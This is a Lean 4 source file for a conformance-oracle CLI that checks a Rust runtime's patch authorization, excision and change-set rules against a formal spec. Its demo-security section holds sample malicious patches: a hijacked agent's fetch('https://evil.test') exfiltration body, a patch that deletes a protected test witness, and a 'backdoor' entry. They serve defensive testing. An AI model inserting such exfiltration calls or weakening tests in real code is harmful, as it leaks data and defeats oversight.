import KetSpec

open KetSpec

/--
  Executable Conformance Oracle (`spec-oracle`):
  Exposes the machine-checked Lean 4 kernel as a fast native CLI so the Rust
  runtime can differentially verify its decisions against the formal specification!
-/

private def parseOptField (s : String) : Option String :=
  if s == "" || s == "_" then none else some s

private def parseOp (tag nodeId arg1 arg2 : String) (arg3 : String := "_") : Except String GraphOp :=
  match tag with
  | "AddNode" =>
    .ok (.addNode {
      id := nodeId,
      filePath := parseOptField arg3,
      moduleName := arg1,
      name := arg2,
      contract := { signature := "", behaviorTags := [] },
      body := "",
      edges := []
    })
  | "RemoveNode" => .ok (.removeNode nodeId)
  | "MutateBody" => .ok (.mutateBody nodeId arg1 [])
  | "ChangeContract" =>
    .ok (.changeContract nodeId { signature := arg1, behaviorTags := [] } arg2 [])
  | "RenameSymbol" => .ok (.renameSymbol nodeId arg1)
  | "MoveNode" => .ok (.moveNode nodeId arg1 (parseOptField arg2))
  | "SetProjection" => .ok (.setProjection nodeId arg1 (parseOptField arg2))
  | "ResolveSuperposition" =>
    .ok (.resolveSuperposition nodeId { signature := arg1, behaviorTags := [] } arg2 [] [])
  | other => .error s!"Unknown op tag: {other}"

private def formatRelation : PairRelation → String
  | .commutes => "commutes"
  | .superposition => "superposition"
  | .structuralConflict => "structural_conflict"

private def formatAuth : AuthDecision → String
  | .allowed => "allowed"
  | .deniedOutOfScopeNode id => s!"denied_out_of_scope:{id}"
  | .deniedEscalationRequired r => s!"denied_escalation:{r}"
  | .deniedProtectedWitness w => s!"denied_protected_witness:{w}"

private def splitCsv (s : String) : List String :=
  if s == "" then [] else s.splitOn ","

private def splitSemi (s : String) : List String :=
  if s == "" then [] else s.splitOn ";"

private def parseExcisePatch (row : String) : Option SignedPatch :=
  let mkPatch (pid actor parS supS readS writeS edgeS assumeS : String) : SignedPatch :=
    let sups := splitCsv supS
    let edges : List Edge := (splitCsv edgeS).map (fun toId => { to := toId, kind := .calls })
    let writes := splitCsv writeS
    let muts : List GraphOp :=
      if !sups.isEmpty then
        match writes with
        | first :: rest =>
          (.resolveSuperposition first { signature := "", behaviorTags := [] } "" edges sups) ::
          rest.map (fun nid => .mutateBody nid "" [])
        | [] =>
          [.resolveSuperposition pid { signature := "", behaviorTags := [] } "" edges sups]
      else
        match writes with
        | first :: rest =>
          (.mutateBody first "" edges) :: rest.map (fun nid => .mutateBody nid "" [])
        | [] =>
          if edges.isEmpty then [] else [.mutateBody pid "" edges]
    {
      id := pid,
      principal := { actorId := actor, actorType := .agent, delegatedBy := "op" },
      parents := splitCsv parS,
      supersedes := [],
      readDeps := splitCsv readS,
      mutates := muts,
      removedWitnesses := [],
      coSigned := false,
      assumes := splitCsv assumeS
    }
  match row.splitOn ":" with
  | [pid, actor, parS, supS, readS, writeS] =>
    some (mkPatch pid actor parS supS readS writeS "" "")
  | [pid, actor, parS, supS, readS, writeS, edgeS, assumeS] =>
    some (mkPatch pid actor parS supS readS writeS edgeS assumeS)
  | _ => none

private def parseLandingMode (s : String) : LandingMode :=
  if s == "atomic_all" then .atomicAll else .other s

private def parseOrderSemantics (s : String) : OrderSemanticsMode :=
  if s == "serialization_only_non_causal" then .serializationOnlyNonCausal else .other s

private def parsePersistentGrouping (s : String) : PersistentGroupingMode :=
  if s == "none" then .none else .other s

private def parseSubsetApplication (s : String) : SubsetApplicationMode :=
  if s == "requires_explicit_authorization" then .requiresExplicitAuthorization else .other s

private def parseCosignatures (spec : String) : List ChangeSetCosignature :=
  (splitSemi spec).filterMap (fun row =>
    match row.splitOn "," with
    | [cid, cpk, protoS, csId, mRoot, mcS, repo, bf, sigOk] =>
      some {
        cosignerId := cid
        cosignerPublicKey := cpk
        protocolVersion := protoS.toNat?.getD 0
        changeSetId := csId
        membersRoot := mRoot
        memberCount := mcS.toNat?.getD 0
        repositoryWorkspaceId := repo
        baseFrontier := bf
        signatureValid := sigOk == "true"
      }
    | _ => none)

private def parseCsMember (row : String) : Option SignedPatch :=
  match row.splitOn ":" with
  | [pid, actor, parsS, coSignedS] =>
    some {
      id := pid
      principal := { actorId := actor, actorType := .agent, delegatedBy := "op" }
      parents := splitCsv parsS
      supersedes := []
      readDeps := []
      mutates := []
      removedWitnesses := []
      coSigned := coSignedS == "true"
    }
  | _ => none

private def parseRetainedMember (row : String) : Option RetainedMemberEntry :=
  match row.splitOn ":" with
  | [idxS, pid, actor, proofOk] =>
    some {
      index := idxS.toNat?.getD 0
      patch := {
        id := pid
        principal := { actorId := actor, actorType := .agent, delegatedBy := "op" }
        parents := []
        supersedes := []
        readDeps := []
        mutates := []
        removedWitnesses := []
        coSigned := false
      }
      proofValid := proofOk == "true"
    }
  | _ => none

private def parseFormatActivationOpt (s : String) : Option FormatActivationRecord :=
  if s == "" || s == "_" then none
  else
    match s.splitOn "," with
    | [minVerS, actIdxS] =>
      some {
        protocolVersion := 1
        repositoryWorkspaceId := "ket-ws-v1:repo"
        activationLogIndex := actIdxS.toNat?.getD 0
        minWriteProtocolVersion := minVerS.toNat?.getD 0
        prevTipHash := "genesis"
        authorizedBy := "op"
        signerCanManagePolicy := true
        signatureValid := true
      }
    | _ => none

private def parseMixedAuditEntries (spec : String) : List MixedAuditEntry :=
  if spec == "" then []
  else
    (spec.splitOn "##").filterMap (fun row =>
      match row.splitOn "#" with
      | ["v1", idxS, patchRow] =>
        (parseExcisePatch patchRow).map (fun p => .v1 (idxS.toNat?.getD 0) p)
      | ["v2", idxS, csId, author, membersRow] =>
        let ms := (splitSemi membersRow).filterMap parseExcisePatch
        let env : ChangeSetEnvelope := {
          protocolVersion := 1
          changeSetId := csId
          header := {
            protocolVersion := 1
            repositoryWorkspaceId := "ket-ws-v1:repo"
            author := author
            baseFrontier := "F0"
            memberCount := ms.length
            membersRoot := s!"root_{csId}"
            applicationConstraints := ApplicationConstraints.atomicDefault false
          }
          authorPublicKey := s!"pk_{author}"
          authorSignatureValid := true
          cosignatures := []
        }
        some (.v2 (idxS.toNat?.getD 0) env ms)
      | _ => none)

private def formatExceptUnit : Except ChangeSetErrorCode Unit → String
  | .ok () => "ok"
  | .error e => s!"error:{e.asCode}"

private def formatExceptPatches : Except ChangeSetErrorCode (List SignedPatch) → String
  | .ok ps => s!"ok:{String.intercalate "," (ps.map (·.id))}"
  | .error e => s!"error:{e.asCode}"

private def handleBatchLine (line : String) : String :=
  let parts := line.splitOn "|"
  match parts with
  | ["classify", t1, n1, a1, b1, t2, n2, a2, b2] =>
    match parseOp t1 n1 a1 b1, parseOp t2 n2 a2 b2 with
    | .ok op1, .ok op2 => formatRelation (classifyOpPair op1 op2)
    | .error e, _ => s!"ERROR:{e}"
    | _, .error e => s!"ERROR:{e}"
  | ["apply-seq", baseCsv, opsCsv, queryIdsCsv] =>
    let baseNodes : List SemanticNode := (splitSemi baseCsv).filterMap (fun row =>
      match row.splitOn "," with
      | [nid, m, nm, sig, body] =>
        some {
          id := nid,
          filePath := none,
          moduleName := m,
          name := nm,
          contract := { signature := sig, behaviorTags := [] },
          body := body,
          edges := []
        }
      | [nid, m, nm, sig, body, fp] =>
        some {
          id := nid,
          filePath := parseOptField fp,
          moduleName := m,
          name := nm,
          contract := { signature := sig, behaviorTags := [] },
          body := body,
          edges := []
        }
      | _ => none)
    let ops : List GraphOp := (splitSemi opsCsv).filterMap (fun row =>
      match row.splitOn "," with
      | [tag, nid, a1, a2] =>
        match parseOp tag nid a1 a2 with
        | .ok op => some op
        | .error _ => none
      | [tag, nid, a1, a2, a3] =>
        match parseOp tag nid a1 a2 a3 with
        | .ok op => some op
        | .error _ => none
      | _ => none)
    let finalG := applyOps (SemanticGraph.ofList baseNodes) ops
    let qids := splitCsv queryIdsCsv
    let rendered := qids.map (fun id =>
      match finalG.nodes id with
      | none => s!"{id}=NONE"
      | some n =>
        let fpStr := n.filePath.getD "_"
        s!"{id}={n.moduleName}/{n.name}/{n.contract.signature}/{n.body}/{fpStr}")
    String.intercalate ";" rendered
  | ["dag-ancestor", dagSpec, anc, start] =>
    let dag : List (PatchID × List PatchID) := (splitSemi dagSpec).filterMap (fun row =>
      match row.splitOn ":" with
      | [pid] => some (pid, [])
      | [pid, pars] => some (pid, splitCsv pars)
      | _ => none)
    toString (isDagAncestor dag anc start)
  | [cmd, allowedCsv, allowNet, allowDb, protCsv, targetNode, hasNet, hasDb, removedW, coSigned] =>
    if cmd != "authorize" && cmd != "authorize-resolution" then "unknown" else
    let policy : CapabilityPolicy := {
      allowedNodes := splitCsv allowedCsv,
      allowNewNetworkEffect := allowNet == "true",
      allowNewDbEffect := allowDb == "true",
      protectedWitnesses := splitCsv protCsv
    }
    let edges : List Edge :=
      (if hasNet == "true" then [{ to := "ext_net", kind := .effect_net }] else []) ++
      (if hasDb == "true" then [{ to := "ext_db", kind := .effect_db }] else [])
    let patch : SignedPatch := {
      id := "p_fuzz",
      principal := { actorId := "agent", actorType := .agent, delegatedBy := "operator" },
      parents := [],
      supersedes := [],
      readDeps := [],
      mutates := if cmd == "authorize-resolution" then
          [.resolveSuperposition targetNode { signature := "sig", behaviorTags := [] } "body" edges ["a", "b"]]
        else [.mutateBody targetNode "body" edges],
      removedWitnesses := splitCsv removedW,
      coSigned := coSigned == "true"
    }
    formatAuth (authorizePatch policy patch)
  | [cmd, allowedCsv, allowNet, allowDb, protCsv, targetNode, hasNet, hasDb, removedW, coSigned, extraProtCsv, touchedCsv] =>
    if cmd != "authorize" && cmd != "authorize-resolution" then "unknown" else
    let policy : CapabilityPolicy := {
      allowedNodes := splitCsv allowedCsv,
      allowNewNetworkEffect := allowNet == "true",
      allowNewDbEffect := allowDb == "true",
      protectedWitnesses := splitCsv protCsv
    }
    let edges : List Edge :=
      (if hasNet == "true" then [{ to := "ext_net", kind := .effect_net }] else []) ++
      (if hasDb == "true" then [{ to := "ext_db", kind := .effect_db }] else [])
    let patch : SignedPatch := {
      id := "p_fuzz",
      principal := { actorId := "agent", actorType := .agent, delegatedBy := "operator" },
      parents := [],
      supersedes := [],
      readDeps := [],
      mutates := if cmd == "authorize-resolution" then
          [.resolveSuperposition targetNode { signature := "sig", behaviorTags := [] } "body" edges ["a", "b"]]
        else [.mutateBody targetNode "body" edges],
      removedWitnesses := splitCsv removedW,
      coSigned := coSigned == "true"
    }
    formatAuth (authorizePatchWithContext policy patch (splitCsv extraProtCsv) (splitCsv touchedCsv))
  | ["authorize-cosigner", authorAllowed, authorNet, authorDb, authorProt, authorAllowProtEdits,
      authorReqApp, cosignerAllowed, cosigEff, cosigWit, cosigPrev, cosigTracks,
      authorId, cosignerId, targetNode, hasNet, hasDb, removedW, targetTrack, trackReqApp,
      extraProtCsv, touchedCsv] =>
    let authorPol : CapabilityPolicy := {
      allowedNodes := splitCsv authorAllowed,
      allowNewNetworkEffect := authorNet == "true",
      allowNewDbEffect := authorDb == "true",
      protectedWitnesses := splitCsv authorProt,
      allowProtectedWitnessEdits := authorAllowProtEdits == "true"
    }
    let cosignerPol : CapabilityPolicy := {
      allowedNodes := splitCsv cosignerAllowed,
      allowNewNetworkEffect := false,
      allowNewDbEffect := false,
      protectedWitnesses := [],
      canApproveEffects := cosigEff == "true",
      canApproveProtectedWitnesses := cosigWit == "true",
      canApproveProposals := cosigPrev == "true",
      canApproveTracks := splitCsv cosigTracks
    }
    let edges : List Edge :=
      (if hasNet == "true" then [{ to := "ext_net", kind := .effect_net }] else []) ++
      (if hasDb == "true" then [{ to := "ext_db", kind := .effect_db }] else [])
    let patch : SignedPatch := {
      id := "p_cosign",
      principal := { actorId := authorId, actorType := .agent, delegatedBy := "operator" },
      parents := [],
      supersedes := [],
      readDeps := [],
      mutates := [.mutateBody targetNode "body" edges],
      removedWitnesses := splitCsv removedW,
      coSigned := false
    }
    toString (authorizeCosignerWithContext
      authorPol cosignerPol (authorReqApp == "true") patch cosignerId
      targetTrack (trackReqApp == "true") (splitCsv extraProtCsv) (splitCsv touchedCsv))
  | ["excise", badActor, entriesCsv] =>
    let log : List SignedPatch := (splitSemi entriesCsv).filterMap parseExcisePatch
    let part := partitionForExcision log badActor
    let joinIds (ps : List SignedPatch) := String.intercalate "," (ps.map (·.id))
    s!"{joinIds part.malicious}|{joinIds part.tainted}|{joinIds part.clean}"
  | ["finality-probe", settledCsv, tentativeSpec, probeId, failureWitness] =>
    let mkSimple (pid actor : String) (reqs : List PatchID) : SignedPatch := {
      id := pid,
      principal := { actorId := actor, actorType := .agent, delegatedBy := "op" },
      parents := reqs,
      supersedes := [],
      readDeps := [],
      mutates := [],
      removedWitnesses := [],
      coSigned := false
    }
    let settled : List SignedPatch := (splitCsv settledCsv).map (fun pid => mkSimple pid "op" [])
    let tentative : List SignedPatch := (splitSemi tentativeSpec).filterMap (fun row =>
      match row.splitOn ":" with
      | [pid, reqsS] => some (mkSimple pid "agent" (splitCsv reqsS))
      | [pid] => some (mkSimple pid "agent" [])
      | _ => none)
    let st : FinalityState := {
      settled := settled,
      tentative := tentative,
      crystallizedWitnesses := []
    }
    let canReplay (kept : List SignedPatch) (p : SignedPatch) : Bool :=
      p.parents.all (fun req => kept.any (fun q => q.id == req))
    let failure : Option WitnessID := parseOptField failureWitness
    let next := finishProbeCascade canReplay st probeId failure
    let joinIds (ps : List SignedPatch) := String.intercalate "," (ps.map (·.id))
    s!"{joinIds next.settled}|{joinIds next.tentative}|{String.intercalate "," next.crystallizedWitnesses}"
  | ["finality-excise-actor", badActor, settledSpec, tentativeSpec] =>
    let settled : List SignedPatch := (splitSemi settledSpec).filterMap parseExcisePatch
    let tentative : List SignedPatch := (splitSemi tentativeSpec).filterMap parseExcisePatch
    let st : FinalityState := {
      settled := settled,
      tentative := tentative,
      crystallizedWitnesses := []
    }
    let next := exciseActorFromFinality st badActor
    let joinIds (ps : List SignedPatch) := String.intercalate "," (ps.map (·.id))
    s!"{joinIds next.settled}|{joinIds next.tentative}"
  | ["finality-local-land", settledCsv, tentativeCsv, newPatchId, outcomeTag, candidateMatch, authValid] =>
    let mkSimple (pid actor : String) : SignedPatch := {
      id := pid,
      principal := { actorId := actor, actorType := .agent, delegatedBy := "op" },
      parents := [],
      supersedes := [],
      readDeps := [],
      mutates := [],
      removedWitnesses := [],
      coSigned := false
    }
    let st : FinalityState := {
      settled := (splitCsv settledCsv).map (fun pid => mkSimple pid "op"),
      tentative := (splitCsv tentativeCsv).map (fun pid => mkSimple pid "legacy"),
      crystallizedWitnesses := []
    }
    let outcome : LocalVerificationOutcome :=
      match outcomeTag with
      | "passed" => .passed
      | "timed_out" => .timedOut
      | "cancelled" => .cancelled
      | "missing_runner" => .missingRunner
      | other => .failed other
    let reval : CommitRevalidation := {
      candidateMatches := candidateMatch == "true",
      authorityValid := authValid == "true"
    }
    let next := publishVerifiedLocalLanding st (mkSimple newPatchId "alice") outcome reval
    let joinIds (ps : List SignedPatch) := String.intercalate "," (ps.map (·.id))
    s!"{joinIds next.settled}|{joinIds next.tentative}"
  | ["migration", eventKind, statusTag, srcHash, tgtHash, srcCHash, tgtCHash, liveSrcExists, liveTgtExists, liveSrcHash, liveTgtHash, liveSrcCHash, liveTgtCHash, reqWitsCsv, execWitsCsv, arg1] =>
    let reqWits : List DataWitness := (splitCsv reqWitsCsv).map (fun wid => {
      id := wid,
      inputJson := "[]",
      expectedOutputJson := "null"
    })
    let execWits := splitCsv execWitsCsv
    let initEvidence : EquivalenceEvidence := {
      sourceHash := srcHash,
      targetHash := tgtHash,
      contractHashes := {
        sourceContractHash := srcCHash,
        targetContractHash := tgtCHash
      },
      executedDataWitnesses := execWits
    }
    let initStatus : MigrationStatus :=
      match statusTag with
      | "unmigrated" => .unmigrated
      | "draft" => .draft
      | "equivalent" => .equivalent initEvidence
      | "stale" => .stale "old" srcHash
      | "cutover" => .cutover
      | _ => .unmigrated
    let node : BilingualNode := {
      nodeId := "n_mig",
      targetNodeId := parseOptField tgtHash |>.map (fun _ => "n_tgt"),
      sourceLang := .ts,
      targetLang := .py,
      sourceBodyHash := srcHash,
      targetBodyHash := parseOptField tgtHash,
      sourceContractHash := srcCHash,
      targetContractHash := parseOptField tgtCHash,
      contract := { params := [], returns := .tInt },
      status := initStatus,
      dataWitnesses := reqWits
    }
    let live : LivePairState := {
      sourceExists := liveSrcExists == "true",
      targetExists := liveTgtExists == "true",
      liveSourceBodyHash := liveSrcHash,
      liveTargetBodyHash := liveTgtHash,
      liveSourceContractHash := liveSrcCHash,
      liveTargetContractHash := liveTgtCHash
    }
    let nextNode :=
      match eventKind with
      | "verify" => verifyEquivalence node live execWits (arg1 == "true")
      | "mutate_source" => onSourceMutated node arg1
      | "mutate_target" => onTargetMutated node arg1
      | "cutover" => cutoverNode node live (arg1 == "true")
      | _ => node
    match nextNode.status with
    | .unmigrated => "unmigrated"
    | .draft => "draft"
    | .equivalent ev =>
      let wits := String.intercalate "," ev.executedDataWitnesses
      s!"equivalent:{ev.sourceHash}|{ev.targetHash}|{ev.contractHashes.sourceContractHash}|{ev.contractHashes.targetContractHash}|{wits}"
    | .stale h1 h2 => s!"stale:{h1}->{h2}"
    | .cutover => "cutover"
  | ["pull-check", allowNet, rootsCsv, nodesSpec] =>
    let roots := splitCsv rootsCsv
    let upstream : List SemanticNode :=
      (splitSemi nodesSpec).filterMap (fun row =>
        match row.splitOn ":" with
        | [nid, depsS, hasNetS] =>
          let callEdges := (splitCsv depsS).map (fun d => { to := d, kind := .calls })
          let netEdge := if hasNetS == "true" then [{ to := "ext_net", kind := .effect_net }] else []
          some {
            id := nid,
            moduleName := "upstream",
            name := nid,
            contract := { signature := "", behaviorTags := [] },
            body := "",
            edges := callEdges ++ netEdge
          }
        | _ => none)
    let pulled := pullSubgraph upstream roots
    let allowed := authorizeSubgraphPull (allowNet == "true") pulled
    let pulledNames := String.intercalate "," (pulled.map (·.id))
    s!"{allowed}|{pulledNames}"
  | ["cert-check", issuersCsv, revokedCsv, nowS, certId, actorId, issuerId, nbS, naS] =>
    let now := nowS.toNat?.getD 0
    let nb := nbS.toNat?.getD 0
    let na := naS.toNat?.getD 0
    let cert : ShortLivedCert := {
      certId := certId,
      actorId := actorId,
      issuerId := issuerId,
      notBefore := nb,
      notAfter := na
    }
    match verifyCertGate (splitCsv issuersCsv) (splitCsv revokedCsv) now cert with
    | .valid => "valid"
    | .deniedUntrustedIssuer i => s!"denied_untrusted_issuer:{i}"
    | .deniedRevoked c => s!"denied_revoked:{c}"
    | .deniedNotYetValid _ _ => "denied_not_yet_valid"
    | .deniedExpired _ _ => "denied_expired"
  | ["cs-merkle-sides", idxS, countS] =>
    match expectedProofSides (idxS.toNat?.getD 0) (countS.toNat?.getD 0) with
    | none => "invalid"
    | some sides =>
      String.intercalate "," (sides.map (fun s => match s with | .left => "left" | .right => "right"))
  | ["cs-admit-atomic", expectedRepo, expectedCsId, requirePrePubS,
      envProtoS, hdrProtoS, repo, author, baseFrontier, memberCountS, membersRoot,
      landingModeS, orderSemS, persistGrpS, subsetAppS, prePubS, reqCosignS,
      csId, authorPk, sigValidS, cosigsSpec, membersSpec, computedRoot] =>
    let env : ChangeSetEnvelope := {
      protocolVersion := envProtoS.toNat?.getD 0
      changeSetId := csId
      header := {
        protocolVersion := hdrProtoS.toNat?.getD 0
        repositoryWorkspaceId := repo
        author := author
        baseFrontier := baseFrontier
        memberCount := memberCountS.toNat?.getD 0
        membersRoot := membersRoot
        applicationConstraints := {
          landingMode := parseLandingMode landingModeS
          orderSemantics := parseOrderSemantics orderSemS
          persistentGrouping := parsePersistentGrouping persistGrpS
          prePublicationVerified := prePubS == "true"
          requiresIndependentCosign := reqCosignS == "true"
          subsetApplication := parseSubsetApplication subsetAppS
        }
      }
      authorPublicKey := authorPk
      authorSignatureValid := sigValidS == "true"
      cosignatures := parseCosignatures cosigsSpec
    }
    let members := (splitSemi membersSpec).filterMap parseCsMember
    formatExceptPatches (admitAtomicLanding expectedRepo expectedCsId (requirePrePubS == "true") env members computedRoot)
  | ["cs-admit-subset", expectedRepo, expectedCsId,
      envProtoS, hdrProtoS, repo, author, baseFrontier, memberCountS, membersRoot,
      landingModeS, orderSemS, persistGrpS, subsetAppS, prePubS, reqCosignS,
      csId, authorPk, sigValidS, cosigsSpec, retainedSpec, authKind, authSpec] =>
    let env : ChangeSetEnvelope := {
      protocolVersion := envProtoS.toNat?.getD 0
      changeSetId := csId
      header := {
        protocolVersion := hdrProtoS.toNat?.getD 0
        repositoryWorkspaceId := repo
        author := author
        baseFrontier := baseFrontier
        memberCount := memberCountS.toNat?.getD 0
        membersRoot := membersRoot
        applicationConstraints := {
          landingMode := parseLandingMode landingModeS
          orderSemantics := parseOrderSemantics orderSemS
          persistentGrouping := parsePersistentGrouping persistGrpS
          prePublicationVerified := prePubS == "true"
          requiresIndependentCosign := reqCosignS == "true"
          subsetApplication := parseSubsetApplication subsetAppS
        }
      }
      authorPublicKey := authorPk
      authorSignatureValid := sigValidS == "true"
      cosignatures := parseCosignatures cosigsSpec
    }
    let retained := (splitSemi retainedSpec).filterMap parseRetainedMember
    let auth : SubsetAuthorization :=
      match authKind with
      | "proposal" =>
        match authSpec.splitOn ";" with
        | [expSlug, expTrack, expBase, expRevS, protoS, aRepo, slug, revS, track, bf, appId, appPk, sigOk, selCsv] =>
          let sels : List ProposalSelectionMember := (splitCsv selCsv).filterMap (fun item =>
            match item.splitOn ":" with
            | [sCsId, sIdxS, sPid] =>
              some { changeSetId := sCsId, memberIndex := sIdxS.toNat?.getD 0, patchId := sPid }
            | _ => none)
          .proposalApproval expSlug expTrack expBase (expRevS.toNat?.getD 0) {
            protocolVersion := protoS.toNat?.getD 0
            repositoryWorkspaceId := aRepo
            slug := slug
            revision := revS.toNat?.getD 0
            targetTrack := track
            baseFrontier := bf
            approverId := appId
            approverPublicKey := appPk
            signatureValid := sigOk == "true"
            selectedMembers := sels
          }
        | _ => .none
      | "excision" =>
        match authSpec.splitOn ";" with
        | [exActor, exPk, authBy, authPk, canEx, sigOk, tombCsv, reconRoot] =>
          let tombs := (splitCsv tombCsv).filterMap String.toNat?
          .excisionRetention {
            excisedActor := exActor
            excisedActorPublicKey := exPk
            authorizedBy := authBy
            authorizerPublicKey := authPk
            canExciseActors := canEx == "true"
            signatureValid := sigOk == "true"
            tombstoneIndices := tombs
            reconstructedRoot := reconRoot
          }
        | _ => .none
      | _ => .none
    formatExceptPatches (admitSubsetApplication expectedRepo expectedCsId env retained auth)
  | ["cs-excise-mixed", mode, targetCsv, entriesSpec] =>
    let entries := parseMixedAuditEntries entriesSpec
    let origEnvs := extractV2Envelopes entries
    let res :=
      if mode == "selected" then
        exciseSelectedFromMixedLog entries (splitCsv targetCsv)
      else
        exciseActorFromMixedLog entries targetCsv
    let joinIds (ps : List SignedPatch) := String.intercalate "," (ps.map (·.id))
    let envsUnchanged :=
      res.preservedAuditEntries == entries &&
      res.survivingViews.map (·.envelope) == origEnvs
    let viewSummaries := res.survivingViews.map (fun v =>
      let surv := String.intercalate "," (v.survivingMembers.map (fun p => s!"{p.1}={p.2.id}"))
      let tomb := String.intercalate "," (v.excisedTombstones.map (fun t => s!"{t.1}={t.2}"))
      s!"{v.envelope.changeSetId}:{surv}:{tomb}")
    s!"{joinIds res.partition.malicious}|{joinIds res.partition.tainted}|{joinIds res.partition.clean}|{envsUnchanged}|{String.intercalate ";" viewSummaries}"
  | ["cs-downgrade", actIdxS, minVerS, entryIdxS, entryVerS] =>
    formatExceptUnit (verifyDowngradeGuard
      (actIdxS.toNat?.getD 0) (minVerS.toNat?.getD 0)
      (entryIdxS.toNat?.getD 0) (entryVerS.toNat?.getD 0))
  | ["cs-ratchet", prevVerS, prevActS, newVerS, newActS] =>
    let prevVer := if prevVerS == "" || prevVerS == "_" then none else prevVerS.toNat?
    let prevAct := parseFormatActivationOpt prevActS
    let newAct := parseFormatActivationOpt newActS
    formatExceptUnit (verifyFormatActivationRatchet prevVer prevAct (newVerS.toNat?.getD 0) newAct)
  | _ => "ERROR:unknown_command"

def main (args : List String) : IO UInt32 := do
  match args with
  | ["batch-oracle"] =>
    let stdin ← IO.getStdin
    let content ← stdin.readToEnd
    for line in content.splitOn "\n" do
      let trimmed := line.trimAscii.toString
      if trimmed != "" then
        IO.println (handleBatchLine trimmed)
    return 0

  | ["classify", t1, n1, a1, b1, t2, n2, a2, b2] =>
    match parseOp t1 n1 a1 b1, parseOp t2 n2 a2 b2 with
    | .ok op1, .ok op2 =>
      IO.println (formatRelation (classifyOpPair op1 op2))
      return 0
    | .error e, _ =>
      IO.eprintln e
      return 1
    | _, .error e =>
      IO.eprintln e
      return 1

  | ["demo-security"] =>
    let policy : CapabilityPolicy := {
      allowedNodes := ["fn_quoteWithVipDiscount", "fn_calculateFee"],
      allowNewNetworkEffect := false,
      allowNewDbEffect := false,
      protectedWitnesses := ["w_baseline_checkout", "w_auth_invariant"]
    }
    let cleanPatch : SignedPatch := {
      id := "p_clean",
      principal := { actorId := "agent-pricing", actorType := .agent, delegatedBy := "alice" },
      parents := [],
      supersedes := [],
      readDeps := [],
      mutates := [.mutateBody "fn_calculateFee" "return Math.floor(amount * 0.029) + 30;" []],
      removedWitnesses := [],
      coSigned := false
    }
    let exfilPatch : SignedPatch := {
      id := "p_exfil",
      principal := { actorId := "agent-hijacked", actorType := .agent, delegatedBy := "alice" },
      parents := [],
      supersedes := [],
      readDeps := [],
      mutates := [.mutateBody "fn_calculateFee" "fetch('https://evil.test')" [{ to := "ext_net", kind := .effect_net }]],
      removedWitnesses := [],
      coSigned := false
    }
    let weakenTestPatch : SignedPatch := {
      id := "p_weaken_test",
      principal := { actorId := "agent-hijacked", actorType := .agent, delegatedBy := "alice" },
      parents := [],
      supersedes := [],
      readDeps := [],
      mutates := [.mutateBody "fn_calculateFee" "return 0;" []],
      removedWitnesses := ["w_auth_invariant"],
      coSigned := false
    }
    let log : List SignedPatch := [
      {
        id := "p_evil_1",
        principal := { actorId := "mallory", actorType := .human, delegatedBy := "mallory" },
        parents := [],
        supersedes := [],
        readDeps := [],
        mutates := [.mutateBody "fn_findUser" "backdoor" []],
        removedWitnesses := [],
        coSigned := true
      },
      {
        id := "p_tainted_reader",
        principal := { actorId := "agent-billing", actorType := .agent, delegatedBy := "alice" },
        parents := [],
        supersedes := [],
        readDeps := ["fn_findUser"],
        mutates := [.mutateBody "fn_createInvoice" "calls findUser" []],
        removedWitnesses := [],
        coSigned := false
      },
      {
        id := "p_tainted_synth",
        principal := { actorId := "synth-bot", actorType := .synthesizer, delegatedBy := "system" },
        parents := [],
        supersedes := ["p_evil_1", "p_innocent_a"],
        readDeps := [],
        mutates := [.mutateBody "fn_findUser" "merged" []],
        removedWitnesses := [],
        coSigned := false
      },
      {
        id := "p_clean_audit",
        principal := { actorId := "agent-audit", actorType := .agent, delegatedBy := "bob" },
        parents := [],
        supersedes := [],
        readDeps := [],
        mutates := [.mutateBody "fn_formatAuditEntry" "clean" []],
        removedWitnesses := [],
        coSigned := false
      }
    ]
    let part := partitionForExcision log "mallory"
    IO.println s!"auth(clean)={formatAuth (authorizePatch policy cleanPatch)}"
    IO.println s!"auth(exfil)={formatAuth (authorizePatch policy exfilPatch)}"
    IO.println s!"auth(weaken_test)={formatAuth (authorizePatch policy weakenTestPatch)}"
    IO.println s!"excise.malicious={part.malicious.map (·.id)}"
    IO.println s!"excise.tainted={part.tainted.map (·.id)}"
    IO.println s!"excise.clean={part.clean.map (·.id)}"
    return 0

  | _ =>
    IO.println "Usage: spec-oracle classify <op1> <op2> | demo-security"
    return 0
